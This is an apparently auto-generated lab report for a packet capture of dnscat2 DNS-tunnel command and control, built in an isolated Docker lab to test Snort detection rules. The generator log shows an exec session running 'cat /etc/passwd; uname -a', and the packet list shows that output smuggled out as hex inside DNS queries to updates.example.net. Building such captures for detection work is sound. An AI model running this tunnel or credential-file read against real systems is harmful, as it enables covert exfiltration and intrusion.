# attack-plain.pcap

<!-- Written by cyberlab 1.8.0 on 2026-12-05T21:28:53Z; regenerate with: cyberlab doc <lab> attack-plain.pcap -->

Domain mode, --no-encryption with a --security=open server: session established, exec output (/etc/passwd) and 18-hex-digit MSG polls; rule 1091206 fires.

| | |
|---|---|
| Mission | dnscat2 DNS tunnel C2 in domain and direct modes (attack) vs ordinary DNS lookups (benign), for Snort 3 rules |
| Standards | [T1071.004](https://attack.mitre.org/techniques/T1071/004/) |
| Lab | `1091205.sg2_dnscat2` |
| Origin | **lab capture** |
| Created | 2026-12-05T21:28:52Z |
| Frames | 78 (ether, pcap) |
| Duration | 24.061013 seconds (first packet 2026-12-05 21:28:20.850985 UTC) |
| Size | 17637 bytes |
| SHA-256 | `cc2f642ccac334e855c4a264057be1f91e3abaac28f85ad11945f0da749976b0` |
| Verification | PASS against `expect.json` |
| cyberlab | 1.8.0 |

## Who is who

**Attacker `172.27.0.2`** (lab service `generator`, `snortg2/kali-tools:20261205`) attacks **Victim `172.27.0.1`** (lab service `victim`, `snortg2/kali-tools:20261205`). The capture ran in the victim's network namespace: the trace shows the traffic as the victim saw it.

```mermaid
flowchart LR
  subgraph net["lab network: internal, no route out"]
    n0["Attacker<br/>172.27.0.2<br/>service generator<br/>snortg2/kali-tools:20261205"]
    n1["Victim<br/>172.27.0.1<br/>service victim<br/>snortg2/kali-tools:20261205"]
  end
  n0 -- "39 frames" --> n1
  n1 -- "39 frames" --> n0
  n1 -.- cap(["capture: tcpdump in the network namespace of service victim"])
  classDef attacker stroke:#d33,stroke-width:3px
  classDef victim stroke:#36c,stroke-width:3px
  class n0 attacker
  class n1 victim
```

| Role | Address | MAC | Lab service (image) | Frames sent | Frames received | Known from |
|---|---|---|---|---|---|---|
| Attacker | `172.27.0.2` | `8a:63:6f:45:11:95` | `generator` (`snortg2/kali-tools:20261205`) | 39 | 39 | Docker, while the lab ran |
| Victim | `172.27.0.1` | `ae:90:ae:50:27:22` | `victim` (`snortg2/kali-tools:20261205`) | 39 | 39 | Docker, while the lab ran |

_The lab's `generator` service is the attacker and its `victim` service the victim: the generator is called the attacker only in attack traces (name starting with `attack`, or a `Traces:` line saying the rule fires). Docker assigns the addresses on each run._

## Standards

The public catalogue entries for what this mission reproduces (the brief's `Standards:` line), with the method the lab follows below them:

| Catalogue | ID | Name, and where the mapping comes from |
|---|---|---|
| ATT&CK technique | [T1071.004](https://attack.mitre.org/techniques/T1071/004/) | Application Layer Protocol: DNS (attack.mitre.org/techniques/T1071/004/, fetched 2026-12-05) |

The entries describe the attack of the whole mission. A benign or control trace does not show it: its description and *Mechanism* say what it shows instead.

**Method followed:** ATT&CK T1071.004 + dnscat2 README (github.com/iagox86/dnscat2: domain mode vs direct "dnscat." mode) → dnscat2 0.07 client --exec session to the Kali dnscat2 server

## What it contains

- **Protocol:** DNS over UDP 53
- **Made for:** snort-rule-generator (unattended, issue #91 batch 2 writer snort-G2): test_rule.sh --attack/--benign, snort.sh probe
- **Mission scope:** DNS tunnelling C2 with dnscat2 (T1071.004); dnscat2 0.07 server and C client
- **Requested:** 2026-12-05: add attack-plain (the encrypted runs only show SYN retransmissions: the Kali 0.07 server answers NXDOMAIN to encrypted sessions under Ruby 3) → attack-plain.pcap

### Exchange

30 of 78 frames, in order, from `tshark -n`: dashed arrows are sent by the victim, solid ones by everyone else.

```mermaid
sequenceDiagram
  participant p0 as Attacker<br/>172.27.0.2
  participant p1 as Victim<br/>172.27.0.1
  p0->>p1: [1] 0.000 s DNS Standard query 0xcd4a TXT 03fe00717c101c00017368202d6…
  p1-->>p0: [2] 0.001 s DNS Standard query response 0xcd4a TXT 03fe00717c101c0001…
  p0->>p1: [3] 0.001 s DNS Standard query 0x787d TXT 20e301717c101ca141.updates.…
  p1-->>p0: [4] 0.001 s DNS Standard query response 0x787d TXT 20e301717c101ca141…
  p0->>p1: [5] 1.004 s DNS Standard query 0xcf4c TXT 406201717c101ca141726f6f743…
  p1-->>p0: [6] 1.004 s DNS Standard query response 0xcf4c TXT 406201717c101ca141…
  p0->>p1: [7] 1.004 s DNS Standard query 0x2f0e MX e89e01717c1079a1413a2f62696e…
  p1-->>p0: [8] 1.005 s DNS Standard query response 0x2f0e No such name MX e89e01…
  p0->>p1: [9] 2.006 s DNS Standard query 0xb987 TXT 36e701717c1079a1413a2f62696…
  p1-->>p0: [10] 2.007 s DNS Standard query response 0xb987 TXT 36e701717c1079a14…
  p0->>p1: [11] 2.007 s DNS Standard query 0x9239 TXT 556f01717c10d6a1416e630a67…
  p1-->>p0: [12] 2.007 s DNS Standard query response 0x9239 TXT 556f01717c10d6a14…
  p0->>p1: [13] 2.007 s DNS Standard query 0x469b CNAME 880b01717c1133a1416c6f67…
  p1-->>p0: [14] 2.007 s DNS Standard query response 0x469b CNAME 880b01717c1133a…
  p0->>p1: [15] 2.007 s DNS Standard query 0x9031 CNAME c83201717c1190a1416e0a6e…
  p1-->>p0: [16] 2.007 s DNS Standard query response 0x9031 CNAME c83201717c1190a…
  p0->>p1: [17] 2.007 s DNS Standard query 0x0ae4 MX ecda01717c11eda141696e2f6e6…
  p1-->>p0: [18] 2.007 s DNS Standard query response 0x0ae4 No such name MX ecda0…
  p0->>p1: [19] 3.009 s DNS Standard query 0x070f CNAME cbb101717c11eda141696e2f…
  p1-->>p0: [20] 3.010 s DNS Standard query response 0x070f CNAME cbb101717c11eda…
  p0->>p1: [21] 3.010 s DNS Standard query 0xd459 MX cfaf01717c124aa1412f7362696…
  p1-->>p0: [22] 3.012 s DNS Standard query response 0xd459 No such name MX cfaf0…
  p0->>p1: [23] 4.014 s DNS Standard query 0x8a0d CNAME 4eb701717c124aa1412f7362…
  p1-->>p0: [24] 4.015 s DNS Standard query response 0x8a0d CNAME 4eb701717c124aa…
  p0->>p1: [25] 4.016 s DNS Standard query 0xb727 MX 5fb601717c12a7a1414d616e616…
  p1-->>p0: [26] 4.016 s DNS Standard query response 0xb727 No such name MX 5fb60…
  p0->>p1: [27] 5.018 s DNS Standard query 0x922a MX fc0f01717c12a7a1414d616e616…
  p1-->>p0: [28] 5.018 s DNS Standard query response 0x922a No such name MX fc0f0…
  p0->>p1: [29] 6.020 s DNS Standard query 0x4b9f CNAME c6dd01717c12a7a1414d616e…
  p1-->>p0: [30] 6.020 s DNS Standard query response 0x4b9f CNAME c6dd01717c12a7a…
  Note over p0,p1: 48 more frame(s) not drawn
```

### Traffic over time

```mermaid
%%{init: {"themeVariables": {"xyChart": {"plotColorPalette": "#3b6fd1"}}}}%%
xychart-beta
  title "Frames per 1 s, all directions"
  x-axis "seconds since the first frame" ["0", "1", "2", "3", "4", "5", "6", "7", "8", "9", "10", "11", "12", "13", "14", "15", "16", "17", "18", "19", "20", "21", "22", "23", "24"]
  y-axis "frames"
  bar [4, 4, 10, 4, 4, 2, 6, 8, 4, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2]
```

### Protocols

```mermaid
pie showData
  title Frames by protocol (the top layer of each frame)
  "DNS" : 78
```

<details>
<summary>tshark output: protocol hierarchy, conversations, first 40 packets</summary>

Protocol hierarchy (`tshark -qz io,phs`):

```text
eth                                      frames:78 bytes:16365
  ip                                     frames:78 bytes:16365
    udp                                  frames:78 bytes:16365
      dns                                frames:78 bytes:16365
```

IPv4 conversations (1, `tshark -qz conv,ip`):

```text
                                               |       <-      | |       ->      | |     Total     |    Relative    |   Duration   |
                                               | Frames  Bytes | | Frames  Bytes | | Frames  Bytes |      Start     |              |
172.27.0.2           <-> 172.27.0.1                39 8701 bytes      39 7664 bytes      78 16 kB         0.000000000        24.0610
```

Packets (first 40 of 78) (`tshark -n -r attack-plain.pcap`):

```text
    1   0.000000   172.27.0.2 → 172.27.0.1   DNS 218 Standard query 0xcd4a TXT 03fe00717c101c00017368202d632027636174202f6574632f7061737377.643b20756e616d65202d613b20736c656570203235272028396335623132 …
    2   0.000559   172.27.0.1 → 172.27.0.2   DNS 249 Standard query response 0xcd4a TXT 03fe00717c101c00017368202d632027636174202f6574632f7061737377.643b20756e616d65202d613b20736c656570203235272028396 …
    3   0.000626   172.27.0.2 → 172.27.0.1   DNS 98 Standard query 0x787d TXT 20e301717c101ca141.updates.example.net
    4   0.000779   172.27.0.1 → 172.27.0.2   DNS 129 Standard query response 0x787d TXT 20e301717c101ca141.updates.example.net TXT
    5   1.003895   172.27.0.2 → 172.27.0.1   DNS 287 Standard query 0xcf4c TXT 406201717c101ca141726f6f743a783a303a303a726f6f743a2f726f6f74.3a2f62696e2f626173680a6461656d6f6e3a783a313a313a6461656d6f6e …
    6   1.004303   172.27.0.1 → 172.27.0.2   DNS 318 Standard query response 0xcf4c TXT 406201717c101ca141726f6f743a783a303a303a726f6f743a2f726f6f74.3a2f62696e2f626173680a6461656d6f6e3a783a313a313a646 …
    7   1.004377   172.27.0.2 → 172.27.0.1   DNS 287 Standard query 0x2f0e MX e89e01717c1079a1413a2f62696e3a2f7573722f7362696e2f6e6f6c6f67.696e0a7379733a783a333a333a7379733a2f6465763a2f7573722f736269. …
    8   1.004590   172.27.0.1 → 172.27.0.2   DNS 287 Standard query response 0x2f0e No such name MX e89e01717c1079a1413a2f62696e3a2f7573722f7362696e2f6e6f6c6f67.696e0a7379733a783a333a333a7379733a2f646 …
    9   2.006269   172.27.0.2 → 172.27.0.1   DNS 287 Standard query 0xb987 TXT 36e701717c1079a1413a2f62696e3a2f7573722f7362696e2f6e6f6c6f67.696e0a7379733a783a333a333a7379733a2f6465763a2f7573722f736269 …
   10   2.006690   172.27.0.1 → 172.27.0.2   DNS 318 Standard query response 0xb987 TXT 36e701717c1079a1413a2f62696e3a2f7573722f7362696e2f6e6f6c6f67.696e0a7379733a783a333a333a7379733a2f6465763a2f75737 …
   11   2.006754   172.27.0.2 → 172.27.0.1   DNS 287 Standard query 0x9239 TXT 556f01717c10d6a1416e630a67616d65733a783a353a36303a67616d6573.3a2f7573722f67616d65733a2f7573722f7362696e2f6e6f6c6f67696e0a …
   12   2.006880   172.27.0.1 → 172.27.0.2   DNS 318 Standard query response 0x9239 TXT 556f01717c10d6a1416e630a67616d65733a783a353a36303a67616d6573.3a2f7573722f67616d65733a2f7573722f7362696e2f6e6f6c6 …
   13   2.006911   172.27.0.2 → 172.27.0.1   DNS 287 Standard query 0x469b CNAME 880b01717c1133a1416c6f67696e0a6c703a783a373a373a6c703a2f7661.722f73706f6f6c2f6c70643a2f7573722f7362696e2f6e6f6c6f67696e …
   14   2.007082   172.27.0.1 → 172.27.0.2   DNS 339 Standard query response 0x469b CNAME 880b01717c1133a1416c6f67696e0a6c703a783a373a373a6c703a2f7661.722f73706f6f6c2f6c70643a2f7573722f7362696e2f6e6f6 …
   15   2.007109   172.27.0.2 → 172.27.0.1   DNS 287 Standard query 0x9031 CNAME c83201717c1190a1416e0a6e6577733a783a393a393a6e6577733a2f7661.722f73706f6f6c2f6e6577733a2f7573722f7362696e2f6e6f6c6f6769 …
   16   2.007325   172.27.0.1 → 172.27.0.2   DNS 339 Standard query response 0x9031 CNAME c83201717c1190a1416e0a6e6577733a783a393a393a6e6577733a2f7661.722f73706f6f6c2f6e6577733a2f7573722f7362696e2f6e6 …
   17   2.007347   172.27.0.2 → 172.27.0.1   DNS 287 Standard query 0x0ae4 MX ecda01717c11eda141696e2f6e6f6c6f67696e0a70726f78793a783a3133.3a31333a70726f78793a2f62696e3a2f7573722f7362696e2f6e6f6c6f67. …
   18   2.007488   172.27.0.1 → 172.27.0.2   DNS 287 Standard query response 0x0ae4 No such name MX ecda01717c11eda141696e2f6e6f6c6f67696e0a70726f78793a783a3133.3a31333a70726f78793a2f62696e3a2f7573722 …
   19   3.009199   172.27.0.2 → 172.27.0.1   DNS 287 Standard query 0x070f CNAME cbb101717c11eda141696e2f6e6f6c6f67696e0a70726f78793a783a3133.3a31333a70726f78793a2f62696e3a2f7573722f7362696e2f6e6f6c6f …
   20   3.009733   172.27.0.1 → 172.27.0.2   DNS 339 Standard query response 0x070f CNAME cbb101717c11eda141696e2f6e6f6c6f67696e0a70726f78793a783a3133.3a31333a70726f78793a2f62696e3a2f7573722f7362696e2 …
   21   3.009804   172.27.0.2 → 172.27.0.1   DNS 287 Standard query 0xd459 MX cfaf01717c124aa1412f7362696e2f6e6f6c6f67696e0a6261636b75703a.783a33343a33343a6261636b75703a2f7661722f6261636b7570733a2f75. …
   22   3.012343   172.27.0.1 → 172.27.0.2   DNS 287 Standard query response 0xd459 No such name MX cfaf01717c124aa1412f7362696e2f6e6f6c6f67696e0a6261636b75703a.783a33343a33343a6261636b75703a2f7661722 …
   23   4.014194   172.27.0.2 → 172.27.0.1   DNS 287 Standard query 0x8a0d CNAME 4eb701717c124aa1412f7362696e2f6e6f6c6f67696e0a6261636b75703a.783a33343a33343a6261636b75703a2f7661722f6261636b7570733a2f …
   24   4.015397   172.27.0.1 → 172.27.0.2   DNS 339 Standard query response 0x8a0d CNAME 4eb701717c124aa1412f7362696e2f6e6f6c6f67696e0a6261636b75703a.783a33343a33343a6261636b75703a2f7661722f6261636b7 …
   25   4.015606   172.27.0.2 → 172.27.0.1   DNS 287 Standard query 0xb727 MX 5fb601717c12a7a1414d616e616765723a2f7661722f6c6973743a2f7573.722f7362696e2f6e6f6c6f67696e0a6972633a783a33393a33393a697263. …
   26   4.016017   172.27.0.1 → 172.27.0.2   DNS 287 Standard query response 0xb727 No such name MX 5fb601717c12a7a1414d616e616765723a2f7661722f6c6973743a2f7573.722f7362696e2f6e6f6c6f67696e0a6972633a7 …
   27   5.017837   172.27.0.2 → 172.27.0.1   DNS 287 Standard query 0x922a MX fc0f01717c12a7a1414d616e616765723a2f7661722f6c6973743a2f7573.722f7362696e2f6e6f6c6f67696e0a6972633a783a33393a33393a697263. …
   28   5.018468   172.27.0.1 → 172.27.0.2   DNS 287 Standard query response 0x922a No such name MX fc0f01717c12a7a1414d616e616765723a2f7661722f6c6973743a2f7573.722f7362696e2f6e6f6c6f67696e0a6972633a7 …
   29   6.019948   172.27.0.2 → 172.27.0.1   DNS 287 Standard query 0x4b9f CNAME c6dd01717c12a7a1414d616e616765723a2f7661722f6c6973743a2f7573.722f7362696e2f6e6f6c6f67696e0a6972633a783a33393a33393a6972 …
   30   6.020455   172.27.0.1 → 172.27.0.2   DNS 339 Standard query response 0x4b9f CNAME c6dd01717c12a7a1414d616e616765723a2f7661722f6c6973743a2f7573.722f7362696e2f6e6f6c6f67696e0a6972633a783a33393a3 …
   31   6.020502   172.27.0.2 → 172.27.0.1   DNS 287 Standard query 0x3352 CNAME 4f7901717c1304a1413533343a3a2f6e6f6e6578697374656e743a2f7573.722f7362696e2f6e6f6c6f67696e0a6e6f626f64793a783a3635353334 …
   32   6.020770   172.27.0.1 → 172.27.0.2   DNS 339 Standard query response 0x3352 CNAME 4f7901717c1304a1413533343a3a2f6e6f6e6578697374656e743a2f7573.722f7362696e2f6e6f6c6f67696e0a6e6f626f64793a783a3 …
   33   6.020796   172.27.0.2 → 172.27.0.1   DNS 287 Standard query 0x74cc MX 984f01717c1361a1416e0a73797374656d642d6e6574776f726b3a783a39.39373a3939373a73797374656d64204e6574776f726b204d616e6167656d. …
   34   6.021099   172.27.0.1 → 172.27.0.2   DNS 287 Standard query response 0x74cc No such name MX 984f01717c1361a1416e0a73797374656d642d6e6574776f726b3a783a39.39373a3939373a73797374656d64204e6574776 …
   35   7.022986   172.27.0.2 → 172.27.0.1   DNS 287 Standard query 0xd054 TXT dffd01717c1361a1416e0a73797374656d642d6e6574776f726b3a783a39.39373a3939373a73797374656d64204e6574776f726b204d616e6167656d …
   36   7.023367   172.27.0.1 → 172.27.0.2   DNS 318 Standard query response 0xd054 TXT dffd01717c1361a1416e0a73797374656d642d6e6574776f726b3a783a39.39373a3939373a73797374656d64204e6574776f726b204d616 …
   37   7.023429   172.27.0.2 → 172.27.0.1   DNS 287 Standard query 0xb474 TXT 34c101717c13bea1416461656d6f6e3a2f7372762f6674703a2f7573722f.7362696e2f6e6f6c6f67696e0a737368643a783a3939333a36353533343a …
   38   7.023577   172.27.0.1 → 172.27.0.2   DNS 318 Standard query response 0xb474 TXT 34c101717c13bea1416461656d6f6e3a2f7372762f6674703a2f7573722f.7362696e2f6e6f6c6f67696e0a737368643a783a3939333a363 …
   39   7.023609   172.27.0.2 → 172.27.0.1   DNS 287 Standard query 0x4825 TXT 988601717c141ba1416173713a783a3939323a36353533343a646e736d61.73713a2f7661722f6c69622f6d6973633a2f7573722f7362696e2f6e6f6c …
   40   7.023728   172.27.0.1 → 172.27.0.2   DNS 318 Standard query response 0x4825 TXT 988601717c141ba1416173713a783a3939323a36353533343a646e736d61.73713a2f7661722f6c69622f6d6973633a2f7573722f7362696 …
… 38 more
```

</details>

## Mechanism: dnscat2 DNS tunnel (T1071.004)

**Who is who:** `generator` = dnscat2 C client 0.07 (the implant), `victim` = dnscat2 Ruby server 0.07 on UDP 53 (attack modes) or dnsmasq (benign). Addresses: see each `out/<trace>.md`.

```mermaid
sequenceDiagram
  participant C as dnscat client
  participant S as dnscat2 server :53
  C->>S: query TXT/CNAME/MX <hex(dnscat packet)>.updates.example.net (or dnscat.<hex>)
  S-->>C: answer carrying <hex(dnscat packet)> in TXT/CNAME/MX data
  loop session (SYN, MSG polls/data, FIN)
    C->>S: next hex-encoded packet
    S-->>C: hex-encoded reply
  end
```

dnscat2 encodes each tunnel packet (packet id, type, session id, sequence numbers, data) as lowercase hex and splits it into DNS labels. In domain mode the labels sit under the attacker's domain; without a domain the client prefixes "dnscat." so the server recognises its traffic.

### In this trace

```mermaid
sequenceDiagram
  participant C as dnscat --no-encryption
  participant S as dnscat2-server --security=open
  C->>S: SYN, then MSG with exec output, then 1 s MSG polls (<hex>.updates.example.net)
  S-->>C: hex replies (NOERROR)
```

### References

- [MITRE ATT&CK T1071.004](https://attack.mitre.org/techniques/T1071/004/)
- [dnscat2 README and protocol docs](https://github.com/iagox86/dnscat2)

## What was checked

Expectations in `expect.json` (written from the mission before the trace was generated):

```json
[
  {"filter": "dns.flags.response == 0 && dns.qry.name contains \"updates.example.net\"", "min": 20, "claim": "tunnel queries under the dnscat2 domain"},
  {"filter": "dns.flags.response == 1 && dns.flags.rcode == 0", "min": 10, "claim": "the server answers (session established, unlike the encrypted runs)"},
  {"filter": "dns", "min": 40, "endpoints": 2}
]
```

Result of the last `cyberlab verify` (`out/verify.json`): **PASS**

- PASS link type ether (Ethernet, Linux cooked or raw IP)
- PASS 78 frames (1..50000)
- PASS 'dns.flags.response == 0 && dns.qry.name contains "updates.example.net"' matches 39 frame(s), expected 20..∞ [claim: tunnel queries under the dnscat2 domain]
- PASS 'dns.flags.response == 1 && dns.flags.rcode == 0' matches 26 frame(s), expected 10..∞ [claim: the server answers (session established, unlike the encrypted runs)]
- PASS 'dns' matches 78 frame(s), expected 40..∞; 2 distinct source(s), expected >= 2

Lab checks at generation: isolation policy, running-lab isolation and teardown passed; the generator exited 0; tcpdump dropped 0 packet(s).

## How it was generated

```mermaid
flowchart LR
  s0["cyberlab run, mode attack-plain"]
  s1["isolation policy checked#59; lab up on an internal network"]
  s2["generator sends the traffic#59; tcpdump captures it in the victim's namespace"]
  s3[("out/attack-plain.pcap, 0 packets dropped")]
  s4["teardown checked: nothing left"]
  s5["verify against expect.json: 5 checks, PASS"]
  s6["out/attack-plain.md"]
  s0 --> s1 --> s2 --> s3 --> s4 --> s5 --> s6
```

- **Generator:** lab — the real tool runs in a lab container (real stack timing and framing)
- **Server/client:** snortg2/kali-tools:20261205 (Kali rolling @sha256:84f3e265…, packages pinned in ../../img/Dockerfile) for victim and generator
- **Command:** `cyberlab run <lab> attack-plain`
- **Environment:** `MODE=attack-plain`, `PCAP=attack-plain`, `CYBERLAB_TIMEOUT=300`

Lab services (resolved `docker-compose.yml` for this mode; one internal network, no published ports):

| Service | Image or build | Runs |
|---|---|---|
| capture | `cyberlab/tools:local` | `tcpdump -Z root -i eth0 -B 32768 --immediate-mode -U -w /cap/attack-plain.pcap udp port 53 or icmp` (network of `service:victim`) |
| generator | `snortg2/kali-tools:20261205` | `bash /lab/gen.sh victim attack-plain` |
| victim | `snortg2/kali-tools:20261205` | `bash /lab/victim.sh attack-plain` |

Images at generation:

| Image | Image ID | Registry digest | Platform |
|---|---|---|---|
| `snortg2/kali-tools:20261205` | `sha256:1b3a473103e2` | — | linux/arm64 |
| `cyberlab/tools:local` | `sha256:38d34b50f18b` | built locally (rebuild it from its Dockerfile) | linux/arm64 |

- **Tools image:** `cyberlab/tools:local` `sha256:38d34b50f18b` (TShark (Wireshark) 4.2.5 (Git commit 798e06a0f7be); tcpdump version 4.99.4; Python 3.12.13)
- **Host:** Docker 29.2.1 on linux/aarch64

Lab input files (recorded at generation; paths relative to the lab directory):

| File | SHA-256 | Now |
|---|---|---|
| [`docker-compose.yml`](../docker-compose.yml) | `cf034a620cba1736…` | same |
| [`gen.sh`](../gen.sh) | `0e825e400a325dd5…` | same |
| [`victim.sh`](../victim.sh) | `9db9d44e59979338…` | same |

Generator output (last 15 lines of [`attack-plain.generator.log`](attack-plain.generator.log)):

```text
[[ ERROR ]] :: DNS: RCODE_NAME_ERROR
[[ ERROR ]] :: DNS: RCODE_NAME_ERROR
[[ ERROR ]] :: DNS: RCODE_NAME_ERROR
[[ ERROR ]] :: DNS: RCODE_NAME_ERROR
[[ WARNING ]] :: exec driver shut down; killing process 14
[[ FATAL ]] :: There are no active sessions left! Goodbye!
[[ WARNING ]] :: Terminating
Creating DNS driver:
 domain = updates.example.net
 host   = 0.0.0.0
 port   = 53
 type   = TXT,CNAME,MX
 server = 172.27.0.1
Creating a exec('sh -c 'cat /etc/passwd; uname -a; sleep 25'') session!
Session established!
```

## How to reproduce

1. Install Docker with Compose v2 and the cyberlab skill (version 1.8.0) from https://github.com/montimage-projects/cyberlab, then build its tools image: `cyberlab build`.
2. Copy this lab directory (`1091205.sg2_dnscat2`) with the input files listed above; check their sha256. `mission.md` and `expect.json` come with it.
3. Run `cyberlab run <lab-dir> attack-plain` with the copy as `<lab-dir>`. It regenerates `out/attack-plain.pcap` and verifies it against `expect.json`; it ends with `RESULT PASS` when the new trace shows what this one shows.

**What "the same" means for a lab capture.** A rerun gives an equivalent trace, not the same file: timestamps, TCP initial sequence numbers, client ports, the addresses Docker assigns (addresses pinned in `docker-compose.yml` stay the same) and the server's own timing change on every run, so the sha256 will differ. The rerun is equivalent when the expectations above pass and the packet list shows the same exchange (same messages, same order, same counts).

To get closer to the original:

- Use the same image versions. Pull by the registry digests in *Images at generation* (`image: name@sha256:…`) instead of a tag that may have moved.
- Built images (`build:`) are rebuilt from their Dockerfiles. Packages installed without a version (apk, apt, pip) can resolve to newer releases: pin them, or reuse the base image digests above.
- Run on the same CPU architecture: arm64 and amd64 hosts pull different image variants.
